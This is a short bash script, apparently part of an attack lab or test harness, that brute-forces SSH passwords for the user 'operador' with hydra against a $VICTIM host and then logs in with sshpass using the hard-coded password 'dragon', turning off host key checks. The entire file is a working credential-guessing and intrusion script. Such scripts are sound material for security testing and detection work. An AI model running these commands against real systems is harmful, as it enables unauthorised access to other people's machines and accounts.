#!/usr/bin/env bash
#brute force + login
source /attacks/00-config.sh
set -x
hydra -l operador -P "$WORDLISTS/passwords.txt" -t 4 -f -I "ssh://$VICTIM" || true
sshpass -p dragon ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
        operador@"$VICTIM" 'id; hostname'
